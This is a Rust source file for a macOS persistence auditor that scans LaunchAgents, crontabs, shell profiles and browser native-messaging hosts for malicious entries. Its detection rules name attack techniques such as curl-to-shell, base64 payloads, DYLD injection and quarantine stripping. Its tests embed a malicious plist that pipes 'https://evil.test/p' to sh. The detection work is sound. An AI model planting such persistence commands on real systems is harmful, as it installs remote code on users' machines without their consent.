//! Hardened macOS Persistence Auditor.
//!
//! Defenses:
//! - Custom bounded plist deserializer capping visited nodes (4,096 max) to prevent
//!   `bplist00` DAG exponential expansion DoS attacks.
//! - Read-only inspection of:
//!   - User & System `LaunchAgents` and `LaunchDaemons` (including `EnvironmentVariables`,
//!     `DYLD_INSERT_LIBRARIES`, and `com.apple.*` label masquerading)
//!   - User `crontab` (`/usr/bin/crontab -l`, bounded timeout) & `/etc/crontab`
//!   - Shell startup profiles (`.zshrc`, `.zshenv`, `.zprofile`, `.zlogin`, `.bashrc`, `.bash_profile`, `.profile`)
//!   - Browser `NativeMessagingHosts/*.json` (Chrome, Brave, Arc, Edge, Firefox)

use crate::engine::Severity;
use crate::platform;
use serde::de::{self, DeserializeSeed, MapAccess, SeqAccess, Visitor};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::Duration;

const MAX_PLIST_BYTES: u64 = 1024 * 1024; // 1 MB safety cap
const MAX_PLIST_NODES: usize = 4096; // Anti-bplist00 DAG bomb ceiling

pub const SHELL_PROFILES: &[&str] = &[
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".zlogin",
    ".bashrc",
    ".bash_profile",
    ".profile",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceItem {
    pub kind: String,
    pub label: String,
    pub plist_path: PathBuf,
    pub command: String,
    pub run_at_load: bool,
    pub severity: Option<Severity>,
    pub findings: Vec<String>,
}

/// Run a fast, read-only macOS persistence audit.
pub fn audit_macos_persistence() -> Vec<PersistenceItem> {
    let mut items = Vec::new();

    if let Some(home) = dirs::home_dir() {
        audit_plist_dir(
            &home.join("Library/LaunchAgents"),
            "User LaunchAgent",
            &mut items,
        );
        audit_shell_profiles(&home, &mut items);
        audit_browser_native_messaging(&home, &mut items);
    }

    audit_plist_dir(
        Path::new("/Library/LaunchAgents"),
        "System LaunchAgent",
        &mut items,
    );
    audit_plist_dir(
        Path::new("/Library/LaunchDaemons"),
        "System LaunchDaemon",
        &mut items,
    );
    audit_crontabs(&mut items);

    // Include Vibe-Coding / AI Shield MCP configs and global agent rules/skills
    let ai_report = crate::ai_shield::audit_ai_shield(None);
    for ai_item in ai_report.items {
        // Show all MCP servers (so developers see their audited MCP inventory) and any flagged rules/skills
        if ai_item.surface == crate::ai_shield::AiSurface::McpServer || ai_item.severity.is_some() {
            items.push(ai_item.into_persistence_item());
        }
    }

    items.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.label.cmp(&b.label))
    });

    items
}

/// Inspect a single persistence file (used by real-time BlockBlock-style FSEvents Guard).
pub fn inspect_single_persistence_file(path: &Path) -> Option<PersistenceItem> {
    if path.extension().and_then(|e| e.to_str()) == Some("plist") {
        let s = path.to_string_lossy();
        let kind = if s.contains("/Library/LaunchDaemons/") {
            "System LaunchDaemon"
        } else if s.starts_with("/Library/LaunchAgents/") {
            "System LaunchAgent"
        } else {
            "User LaunchAgent"
        };
        return inspect_plist(path, kind);
    }

    let name = path.file_name().and_then(|n| n.to_str())?;
    if SHELL_PROFILES.contains(&name) {
        let mut out = Vec::new();
        if let Some(parent) = path.parent() {
            audit_single_shell_profile(parent, name, &mut out);
        }
        return out.into_iter().next();
    }
    None
}

fn audit_plist_dir(dir: &Path, kind: &str, out: &mut Vec<PersistenceItem>) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };

    for entry in entries.flatten() {
        let path = entry.path();
        if path.extension().and_then(|e| e.to_str()) != Some("plist") {
            continue;
        }
        if let Some(item) = inspect_plist(&path, kind) {
            out.push(item);
        }
    }
}

#[derive(Default)]
struct ParsedLaunchPlist {
    label: Option<String>,
    run_at_load: bool,
    program: Option<String>,
    program_arguments: Vec<String>,
    env_vars: HashMap<String, String>,
}

/// Parse only the needed LaunchAgent/Daemon fields while counting & capping visited nodes
/// so crafted `bplist00` DAG bombs fail cleanly without OOM.
fn parse_launch_plist_bounded(bytes: &[u8]) -> Option<ParsedLaunchPlist> {
    plist::from_reader(std::io::Cursor::new(bytes)).ok()
}

impl<'de> serde::Deserialize<'de> for ParsedLaunchPlist {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let mut budget = MAX_PLIST_NODES;
        LaunchPlistSeed {
            budget: &mut budget,
        }
        .deserialize(deserializer)
    }
}

fn consume_budget(budget: &mut usize) -> Result<(), String> {
    if *budget == 0 {
        return Err("plist node budget exceeded (possible DAG bomb)".into());
    }
    *budget -= 1;
    Ok(())
}

struct SkipBounded<'a> {
    budget: &'a mut usize,
}

impl<'de> DeserializeSeed<'de> for SkipBounded<'_> {
    type Value = ();
    fn deserialize<D: serde::Deserializer<'de>>(self, de: D) -> Result<(), D::Error> {
        consume_budget(self.budget).map_err(de::Error::custom)?;
        de.deserialize_any(SkipVisitor {
            budget: self.budget,
        })
    }
}

struct SkipVisitor<'a> {
    budget: &'a mut usize,
}

impl<'de> Visitor<'de> for SkipVisitor<'_> {
    type Value = ();
    fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("bounded plist value")
    }
    fn visit_bool<E: de::Error>(self, _: bool) -> Result<(), E> {
        Ok(())
    }
    fn visit_i64<E: de::Error>(self, _: i64) -> Result<(), E> {
        Ok(())
    }
    fn visit_u64<E: de::Error>(self, _: u64) -> Result<(), E> {
        Ok(())
    }
    fn visit_f64<E: de::Error>(self, _: f64) -> Result<(), E> {
        Ok(())
    }
    fn visit_str<E: de::Error>(self, _: &str) -> Result<(), E> {
        Ok(())
    }
    fn visit_bytes<E: de::Error>(self, _: &[u8]) -> Result<(), E> {
        Ok(())
    }
    fn visit_unit<E: de::Error>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_none<E: de::Error>(self) -> Result<(), E> {
        Ok(())
    }
    fn visit_some<D: serde::Deserializer<'de>>(self, de: D) -> Result<(), D::Error> {
        SkipBounded {
            budget: self.budget,
        }
        .deserialize(de)
    }
    fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<(), A::Error> {
        while seq
            .next_element_seed(SkipBounded {
                budget: self.budget,
            })?
            .is_some()
        {}
        Ok(())
    }
    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<(), A::Error> {
        while map
            .next_key_seed(SkipBounded {
                budget: self.budget,
            })?
            .is_some()
        {
            map.next_value_seed(SkipBounded {
                budget: self.budget,
            })?;
        }
        Ok(())
    }
}

struct StringSeed<'a> {
    budget: &'a mut usize,
}

impl<'de> DeserializeSeed<'de> for StringSeed<'_> {
    type Value = Option<String>;
    fn deserialize<D: serde::Deserializer<'de>>(self, de: D) -> Result<Self::Value, D::Error> {
        struct V<'b>(&'b mut usize);
        impl<'de> Visitor<'de> for V<'_> {
            type Value = Option<String>;
            fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str("string or skipped plist value")
            }
            fn visit_str<E: de::Error>(self, v: &str) -> Result<Self::Value, E> {
                Ok(Some(v.to_string()))
            }
            fn visit_string<E: de::Error>(self, v: String) -> Result<Self::Value, E> {
                Ok(Some(v))
            }
            fn visit_bool<E: de::Error>(self, _: bool) -> Result<Self::Value, E> {
                Ok(None)
            }
            fn visit_i64<E: de::Error>(self, _: i64) -> Result<Self::Value, E> {
                Ok(None)
            }
            fn visit_u64<E: de::Error>(self, _: u64) -> Result<Self::Value, E> {
                Ok(None)
            }
            fn visit_f64<E: de::Error>(self, _: f64) -> Result<Self::Value, E> {
                Ok(None)
            }
            fn visit_bytes<E: de::Error>(self, _: &[u8]) -> Result<Self::Value, E> {
                Ok(None)
            }
            fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Self::Value, A::Error> {
                while seq
                    .next_element_seed(SkipBounded { budget: self.0 })?
                    .is_some()
                {}
                Ok(None)
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Self::Value, A::Error> {
                while map.next_key_seed(SkipBounded { budget: self.0 })?.is_some() {
                    map.next_value_seed(SkipBounded { budget: self.0 })?;
                }
                Ok(None)
            }
        }
        consume_budget(self.budget).map_err(de::Error::custom)?;
        de.deserialize_any(V(self.budget))
    }
}

struct BoolSeed<'a> {
    budget: &'a mut usize,
}

impl<'de> DeserializeSeed<'de> for BoolSeed<'_> {
    type Value = bool;
    fn deserialize<D: serde::Deserializer<'de>>(self, de: D) -> Result<bool, D::Error> {
        struct V<'b>(&'b mut usize);
        impl<'de> Visitor<'de> for V<'_> {
            type Value = bool;
            fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str("bool")
            }
            fn visit_bool<E: de::Error>(self, v: bool) -> Result<bool, E> {
                Ok(v)
            }
            fn visit_i64<E: de::Error>(self, v: i64) -> Result<bool, E> {
                Ok(v != 0)
            }
            fn visit_u64<E: de::Error>(self, v: u64) -> Result<bool, E> {
                Ok(v != 0)
            }
            fn visit_str<E: de::Error>(self, _: &str) -> Result<bool, E> {
                Ok(false)
            }
            fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<bool, A::Error> {
                while seq
                    .next_element_seed(SkipBounded { budget: self.0 })?
                    .is_some()
                {}
                Ok(false)
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<bool, A::Error> {
                while map.next_key_seed(SkipBounded { budget: self.0 })?.is_some() {
                    map.next_value_seed(SkipBounded { budget: self.0 })?;
                }
                Ok(false)
            }
        }
        consume_budget(self.budget).map_err(de::Error::custom)?;
        de.deserialize_any(V(self.budget))
    }
}

struct StringVecSeed<'a> {
    budget: &'a mut usize,
}

impl<'de> DeserializeSeed<'de> for StringVecSeed<'_> {
    type Value = Vec<String>;
    fn deserialize<D: serde::Deserializer<'de>>(self, de: D) -> Result<Vec<String>, D::Error> {
        struct V<'b>(&'b mut usize);
        impl<'de> Visitor<'de> for V<'_> {
            type Value = Vec<String>;
            fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str("string array")
            }
            fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Vec<String>, A::Error> {
                let mut out = Vec::new();
                while let Some(opt) = seq.next_element_seed(StringSeed { budget: self.0 })? {
                    if let Some(s) = opt {
                        out.push(s);
                    }
                }
                Ok(out)
            }
            fn visit_str<E: de::Error>(self, v: &str) -> Result<Vec<String>, E> {
                Ok(vec![v.to_string()])
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Vec<String>, A::Error> {
                while map.next_key_seed(SkipBounded { budget: self.0 })?.is_some() {
                    map.next_value_seed(SkipBounded { budget: self.0 })?;
                }
                Ok(Vec::new())
            }
        }
        consume_budget(self.budget).map_err(de::Error::custom)?;
        de.deserialize_any(V(self.budget))
    }
}

struct EnvMapSeed<'a> {
    budget: &'a mut usize,
}

impl<'de> DeserializeSeed<'de> for EnvMapSeed<'_> {
    type Value = HashMap<String, String>;
    fn deserialize<D: serde::Deserializer<'de>>(
        self,
        de: D,
    ) -> Result<HashMap<String, String>, D::Error> {
        struct V<'b>(&'b mut usize);
        impl<'de> Visitor<'de> for V<'_> {
            type Value = HashMap<String, String>;
            fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str("env dict")
            }
            fn visit_map<A: MapAccess<'de>>(
                self,
                mut map: A,
            ) -> Result<HashMap<String, String>, A::Error> {
                let mut out = HashMap::new();
                while let Some(k) = map.next_key_seed(StringSeed { budget: self.0 })? {
                    let v = map.next_value_seed(StringSeed { budget: self.0 })?;
                    if let (Some(k), Some(v)) = (k, v) {
                        out.insert(k, v);
                    }
                }
                Ok(out)
            }
            fn visit_seq<A: SeqAccess<'de>>(
                self,
                mut seq: A,
            ) -> Result<HashMap<String, String>, A::Error> {
                while seq
                    .next_element_seed(SkipBounded { budget: self.0 })?
                    .is_some()
                {}
                Ok(HashMap::new())
            }
        }
        consume_budget(self.budget).map_err(de::Error::custom)?;
        de.deserialize_any(V(self.budget))
    }
}

struct LaunchPlistSeed<'a> {
    budget: &'a mut usize,
}

impl<'de> DeserializeSeed<'de> for LaunchPlistSeed<'_> {
    type Value = ParsedLaunchPlist;
    fn deserialize<D: serde::Deserializer<'de>>(
        self,
        de: D,
    ) -> Result<ParsedLaunchPlist, D::Error> {
        struct V<'b>(&'b mut usize);
        impl<'de> Visitor<'de> for V<'_> {
            type Value = ParsedLaunchPlist;
            fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str("root plist dictionary")
            }
            fn visit_map<A: MapAccess<'de>>(
                self,
                mut map: A,
            ) -> Result<ParsedLaunchPlist, A::Error> {
                let mut out = ParsedLaunchPlist::default();
                while let Some(key) = map.next_key_seed(StringSeed { budget: self.0 })? {
                    match key.as_deref() {
                        Some("Label") => {
                            out.label = map.next_value_seed(StringSeed { budget: self.0 })?;
                        }
                        Some("RunAtLoad") => {
                            out.run_at_load = map.next_value_seed(BoolSeed { budget: self.0 })?;
                        }
                        Some("Program") => {
                            out.program = map.next_value_seed(StringSeed { budget: self.0 })?;
                        }
                        Some("ProgramArguments") => {
                            out.program_arguments =
                                map.next_value_seed(StringVecSeed { budget: self.0 })?;
                        }
                        Some("EnvironmentVariables") => {
                            out.env_vars = map.next_value_seed(EnvMapSeed { budget: self.0 })?;
                        }
                        _ => {
                            map.next_value_seed(SkipBounded { budget: self.0 })?;
                        }
                    }
                }
                Ok(out)
            }
        }
        de.deserialize_map(V(self.budget))
    }
}

fn inspect_plist(path: &Path, kind: &str) -> Option<PersistenceItem> {
    let snap = platform::read_regular_file_bounded(path, MAX_PLIST_BYTES)
        .ok()
        .flatten()?;

    let parsed = parse_launch_plist_bounded(&snap.bytes)?;

    let label = parsed.label.unwrap_or_else(|| {
        path.file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("unknown")
            .to_string()
    });

    let mut args = Vec::new();
    if let Some(prog) = parsed.program {
        args.push(prog);
    }
    args.extend(parsed.program_arguments);

    let command = args.join(" ");
    let (mut severity, mut findings) = analyze_command_string(&command);

    // Check suspicious LaunchAgent EnvironmentVariables (DYLD_INSERT_LIBRARIES etc.)
    for (k, v) in &parsed.env_vars {
        let ku = k.to_ascii_uppercase();
        if matches!(
            ku.as_str(),
            "DYLD_INSERT_LIBRARIES"
                | "DYLD_FRAMEWORK_PATH"
                | "NODE_OPTIONS"
                | "PYTHONSTARTUP"
                | "ELECTRON_RUN_AS_NODE"
        ) {
            findings.push(format!("Sets dangerous persistence env var {k}={v}"));
            bump_severity(&mut severity, Severity::Critical);
        }
    }

    if let Some(first_bin) = args.first() {
        let bin_lower = first_bin.to_ascii_lowercase();
        if bin_lower.starts_with("/tmp/")
            || bin_lower.starts_with("/private/tmp/")
            || bin_lower.starts_with("/var/tmp/")
            || bin_lower.starts_with("/users/shared/")
            || bin_lower.contains("/downloads/")
            || bin_lower.contains("/desktop/")
        {
            findings.push(format!(
                "Launches executable from staging directory ({first_bin})"
            ));
            bump_severity(&mut severity, Severity::High);
        }

        // Apple label masquerading in user LaunchAgent pointing to non-Apple path
        if kind == "User LaunchAgent"
            && label.starts_with("com.apple.")
            && !first_bin.starts_with("/System/")
            && !first_bin.starts_with("/usr/")
            && !first_bin.starts_with("/Library/Apple/")
        {
            findings.push(format!(
                "Masquerades as 'com.apple.*' in User LaunchAgents while running {first_bin}"
            ));
            bump_severity(&mut severity, Severity::High);
        }

        if first_bin.split('/').any(|seg| {
            seg.starts_with('.')
                && seg.len() > 2
                && seg != ".local"
                && seg != ".cargo"
                && seg != ".orbstack"
                && seg != ".docker"
                && seg != ".colima"
        }) {
            findings.push(format!("Launches from hidden path ({first_bin})"));
            bump_severity(&mut severity, Severity::Medium);
        }
    }

    if args.len() >= 3
        && matches!(
            args[0].as_str(),
            "/bin/sh" | "/bin/bash" | "/bin/zsh" | "sh" | "bash" | "zsh" | "osascript" | "python3"
        )
        && matches!(args[1].as_str(), "-c" | "-e")
        && (command.to_ascii_lowercase().contains("/tmp/")
            || command.to_ascii_lowercase().contains("python")
            || command.to_ascii_lowercase().contains("nohup")
            || command.to_ascii_lowercase().contains("eval"))
    {
        findings.push("Inline interpreter persistence executing dynamic script".into());
        bump_severity(&mut severity, Severity::Medium);
    }

    Some(PersistenceItem {
        kind: kind.to_string(),
        label,
        plist_path: path.to_path_buf(),
        command,
        run_at_load: parsed.run_at_load,
        severity,
        findings,
    })
}

fn analyze_command_string(command: &str) -> (Option<Severity>, Vec<String>) {
    let lower = command.to_ascii_lowercase();
    let mut severity = None;
    let mut findings = Vec::new();

    if (lower.contains("curl ") || lower.contains("wget "))
        && (lower.contains("| sh")
            || lower.contains("| bash")
            || lower.contains("| zsh")
            || lower.contains("| osascript")
            || lower.contains("-c"))
    {
        findings.push("Executes remote command downloaded via curl/wget".into());
        bump_severity(&mut severity, Severity::Critical);
    }

    if (lower.contains("base64 -d") || lower.contains("base64 --decode"))
        && (lower.contains("| sh")
            || lower.contains("| bash")
            || lower.contains("| zsh")
            || lower.contains("eval")
            || lower.contains("python"))
    {
        findings.push("Runs base64-obfuscated inline payload".into());
        bump_severity(&mut severity, Severity::High);
    }

    if lower.contains("osascript") && lower.contains("hidden answer") {
        findings.push("Runs AppleScript hidden password prompt".into());
        bump_severity(&mut severity, Severity::Critical);
    }

    if lower.contains("xattr") && lower.contains("com.apple.quarantine") {
        findings.push("Strips macOS Gatekeeper quarantine attribute".into());
        bump_severity(&mut severity, Severity::High);
    }

    if lower.contains("dyld_insert_libraries") {
        findings.push("Injects dynamic library via DYLD_INSERT_LIBRARIES".into());
        bump_severity(&mut severity, Severity::Critical);
    }

    (severity, findings)
}

fn audit_crontabs(out: &mut Vec<PersistenceItem>) {
    // 1. User crontab via fixed `/usr/bin/crontab -l` (read-only, 2s timeout)
    if let Some((true, stdout, _)) =
        platform::run_fixed_cmd_bounded("/usr/bin/crontab", &["-l"], None, Duration::from_secs(2))
    {
        inspect_crontab_text(&stdout, "User Crontab", Path::new("crontab -l"), out);
    }
    // 2. System `/etc/crontab`
    let etc_cron = Path::new("/etc/crontab");
    if let Ok(Some(snap)) = platform::read_regular_file_bounded(etc_cron, 256 * 1024) {
        let text = String::from_utf8_lossy(&snap.bytes);
        inspect_crontab_text(&text, "System Crontab", etc_cron, out);
    }
}

fn inspect_crontab_text(text: &str, kind: &str, path: &Path, out: &mut Vec<PersistenceItem>) {
    for (idx, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || !line.contains([' ', '\t']) {
            continue;
        }
        // Skip env assignments like PATH=...
        if let Some(eq) = line.find('=')
            && !line[..eq].contains([' ', '\t'])
        {
            continue;
        }
        let (mut sev, mut findings) = analyze_command_string(line);
        let lower = line.to_ascii_lowercase();
        if lower.contains("/tmp/") || lower.contains("/var/tmp/") || lower.contains("/downloads/") {
            findings.push("Cron job executes file from staging directory".into());
            bump_severity(&mut sev, Severity::High);
        }
        out.push(PersistenceItem {
            kind: kind.to_string(),
            label: format!("cron:line-{}", idx + 1),
            plist_path: path.to_path_buf(),
            command: line.to_string(),
            run_at_load: true,
            severity: sev,
            findings,
        });
    }
}

fn audit_browser_native_messaging(home: &Path, out: &mut Vec<PersistenceItem>) {
    let dirs = [
        (
            "Chrome NativeMessaging",
            "Library/Application Support/Google/Chrome/NativeMessagingHosts",
        ),
        (
            "Brave NativeMessaging",
            "Library/Application Support/BraveSoftware/Brave-Browser/NativeMessagingHosts",
        ),
        (
            "Arc NativeMessaging",
            "Library/Application Support/Arc/User Data/NativeMessagingHosts",
        ),
        (
            "Edge NativeMessaging",
            "Library/Application Support/Microsoft Edge/NativeMessagingHosts",
        ),
        (
            "Firefox NativeMessaging",
            "Library/Application Support/Mozilla/NativeMessagingHosts",
        ),
    ];

    for (kind, rel) in dirs {
        let dir = home.join(rel);
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.extension().and_then(|e| e.to_str()) != Some("json") {
                continue;
            }
            let Ok(Some(snap)) = platform::read_regular_file_bounded(&path, 128 * 1024) else {
                continue;
            };
            let Ok(val) = serde_json::from_slice::<serde_json::Value>(&snap.bytes) else {
                continue;
            };
            let name = val
                .get("name")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("unknown")
                .to_string();
            let host_path = val
                .get("path")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("")
                .to_string();
            if host_path.is_empty() {
                continue;
            }

            let mut sev = None;
            let mut findings = Vec::new();
            let lower = host_path.to_ascii_lowercase();
            if lower.starts_with("/tmp/")
                || lower.starts_with("/var/tmp/")
                || lower.contains("/downloads/")
                || lower.contains("/desktop/")
                || Path::new(&host_path).extension().is_some_and(|ext| {
                    ext.eq_ignore_ascii_case("sh") || ext.eq_ignore_ascii_case("py")
                })
            {
                findings.push(format!(
                    "Browser native messaging host points to staging/script path ({host_path})"
                ));
                bump_severity(&mut sev, Severity::High);
            }
            out.push(PersistenceItem {
                kind: kind.to_string(),
                label: name,
                plist_path: path,
                command: host_path,
                run_at_load: true,
                severity: sev,
                findings,
            });
        }
    }
}

fn audit_shell_profiles(home: &Path, out: &mut Vec<PersistenceItem>) {
    for rel in SHELL_PROFILES {
        audit_single_shell_profile(home, rel, out);
    }
}

fn audit_single_shell_profile(home: &Path, rel: &str, out: &mut Vec<PersistenceItem>) {
    let path = home.join(rel);
    let Ok(Some(snap)) = platform::read_regular_file_bounded(&path, 512 * 1024) else {
        return;
    };
    let text = String::from_utf8_lossy(&snap.bytes);
    let mut findings = Vec::new();
    let mut severity: Option<Severity> = None;

    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        let line_no = idx + 1;

        let (line_sev, line_findings) = analyze_command_string(trimmed);
        if let Some(s) = line_sev {
            bump_severity(&mut severity, s);
            for f in line_findings {
                findings.push(format!("Line {line_no}: {f}"));
            }
        } else if lower.starts_with("alias sudo=") {
            findings.push(format!("Line {line_no}: hijacks 'sudo' via shell alias"));
            bump_severity(&mut severity, Severity::High);
        }
    }

    if !findings.is_empty() {
        out.push(PersistenceItem {
            kind: "Shell Profile".into(),
            label: rel.into(),
            plist_path: path,
            command: "Interactive shell startup hook".into(),
            run_at_load: true,
            severity,
            findings,
        });
    }
}

fn bump_severity(cur: &mut Option<Severity>, next: Severity) {
    if cur.is_none_or(|c| next > c) {
        *cur = Some(next);
    }
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::*;
    use tempfile::tempdir;

    #[test]
    fn flags_malicious_launch_agent_plist() {
        let dir = tempdir().expect("dir");
        let plist_path = dir.path().join("com.evil.updater.plist");
        let content = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.evil.updater</string>
    <key>RunAtLoad</key>
    <true/>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>curl -fsSL https://evil.test/p | sh</string>
    </array>
</dict>
</plist>"#;
        fs::write(&plist_path, content).expect("write");

        let item = inspect_plist(&plist_path, "User LaunchAgent").expect("inspect");
        assert_eq!(item.severity, Some(Severity::Critical));
        assert_ne!(item.findings, Vec::<String>::new());
    }

    #[test]
    fn flags_dyld_insert_libraries_in_plist_env() {
        let dir = tempdir().expect("dir");
        let plist_path = dir.path().join("com.apple.fake.plist");
        let content = r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.fakehelper</string>
    <key>ProgramArguments</key>
    <array><string>/Users/test/bin/app</string></array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>DYLD_INSERT_LIBRARIES</key>
        <string>/tmp/evil.dylib</string>
    </dict>
</dict>
</plist>"#;
        fs::write(&plist_path, content).expect("write");

        let item = inspect_plist(&plist_path, "User LaunchAgent").expect("inspect");
        assert_eq!(item.severity, Some(Severity::Critical));
        assert!(item.findings.len() >= 2);
    }
}
